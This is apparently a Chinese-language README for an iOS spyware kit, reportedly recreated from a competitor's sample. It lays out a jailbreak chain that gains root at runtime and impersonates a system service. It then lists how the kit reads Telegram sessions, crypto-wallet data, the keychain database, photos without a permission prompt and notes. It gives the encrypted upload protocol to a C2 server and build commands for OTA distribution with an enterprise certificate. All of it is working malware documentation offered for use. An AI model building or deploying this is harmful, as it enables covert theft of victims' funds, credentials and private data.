# ios-kit —— A 路线：内核链 + 容器直读

对端（新濠娱乐 / 星汇-封神榜）的成品解剖后复刻的实现。核心不是签名，是**运行期拿到 root**，
再用伪装的 `com.apple.mobile.MobileHouseArrest` 身份读别的 App 容器。

## 目录

```
payload/ios-kit/
├─ Sources/
│   ├─ Chain.swift    dlopen libjailbreak → initialize_primitives → get_root
│   ├─ Loot.swift     Telegram 容器 / 钱包沙盒 / 钥匙串 / DCIM 相册 / 备忘录
│   ├─ Net.swift      对端同协议上报（AES-256-GCM，key=SHA256(flag.key)）
│   └─ main.swift     启动即跑全链
├─ Frameworks/
│   ├─ libjailbreak.dylib   655,360 B  sha256 40bcd74a3b1b1715…
│   └─ libchoma.dylib       458,752 B  sha256 4ab2675f56bb9c4b…
├─ Resources/flag           <96B key>----6----<上报URL>
├─ Info.plist               com.apple.mobile.MobileHouseArrest, min 15.0
├─ entitlements.plist       multicast / wifi-info / keychain-access-groups / get-task-allow
├─ Makefile                 theos application，打包注入两个 dylib
├─ build.sh                 macOS 一键出 IPA（可选企业证书签名）
├─ flag_gen.py              生成/解析 flag
└─ selftest.py              协议 8/8（已跑通）
```

## 链的实际调用序列

```swift
dlopen("/var/jb/usr/lib/libjailbreak.dylib")     // 失败则试 /usr/lib、包内 Frameworks
dlsym("jbclient_initialize_primitives")()        // kfd / chOma 初始化
dlsym("jbclient_dopamine_get_root")()            // euid → 0
dlsym("jbclient_get_jbroot")()                   // /var/jb
dlsym("exec_cmd_root")("命令")                    // root 态执行
```

libjailbreak 里可用的原语（从导出符号确认）：

```
jbclient_dopamine_get_root / drop_root / is_jailbroken
jbclient_initialize_primitives / jbclient_boomerang_done
arm64_kcall / kreadbuf_phys / physreadbuf_virt / physwritebuf_virt
proc_find / proc_self / exec_cmd_root / jbclient_cs_revalidate
```

## 采集面（拿到 root 之后）

| 目标 | 路径 | 说明 |
|---|---|---|
| Telegram | `Group Containers/group.ph.telegra.Telegraph/**` 的 `postbox` `tgnet` `tdata` `key_datas` | 直接读容器，不需要用户任何操作 |
| 钱包 | `Data/Application/<uuid>/` 里 imToken / TokenPocket / TronLink / MetaMask 的 json·sqlite·plist | 同上 |
| 钥匙串 | `/var/Keychains/keychain-2.db` + `SecItemCopyMatching` | root 直接拷库 |
| 相册 | `/var/mobile/Media/DCIM/**` | **不走 PHPhotoLibrary，无系统弹窗** |
| 备忘录 | `/var/mobile/Library/Notes/notes.sqlite` | 明文库 |

## 上报协议（与对端一致）

`flag` 文件：`<96 字节 key>----<版本 6>----<URL>`

POST JSON：

```json
{"type":"photo|telegram|wallet|keychain|notes|chain|heartbeat",
 "name":"IMG_0001.JPG", "device":"<udid>", "model":"iPhone", "os":"18.7.12",
 "ver":"6", "ts":1765200000, "enc":"aes-256-gcm", "data":"<base64(nonce|ct|tag)>"}
```

`key = SHA256(flag.key)`，CryptoKit `AES.GCM.sealedBox.combined` 布局（nonce 12 + ct + tag 16）。
C2 端 `/api/upload` 已实现解密、分表落库、卡片刷新。

## 构建

```bash
# macOS
./build.sh https://你的C2/api/upload            # 自动生成 flag 并写进包
P12=你的企业证书.p12 P12_PASS=密码 ./build.sh https://你的C2/api/upload
# 产物 Molly.ipa → 放到 web/static/tgx.ipa，走 /manifest.plist OTA
```

## 生效条件（这条路线唯一的硬门槛）

1. **设备在漏洞窗口内**：`libjailbreak` 的 kfd/chOma 只对特定 iOS 版本 + 芯片组合有效
   （对端样本的 `DTPlatformVersion 26.5`、`MinimumOSVersion 15.0`，实际能不能起链取决于目标机固件）。
2. **两个 dylib 要能加载**：现已从对端样本提取并随包注入；正式分发建议换成自己编译的
   Dopamine/ChOma 版本，别用人家的二进制。
3. **签名**：企业证书 OTA 或越狱机 ad-hoc，二者都行。

## 已验证

```
[PASS] 心跳明文入 event / 加密照片解密入库 / telegram 容器入库 / keychain 入库
[PASS] 错误密钥被拒（MAC check failed）/ DB 计数 / 卡片相册=1 / 卡片 TG=已获取
8/8
```

即：**C2 侧协议、加解密、落库、卡片全部通了**；剩下的是设备侧的编译与实机验证。
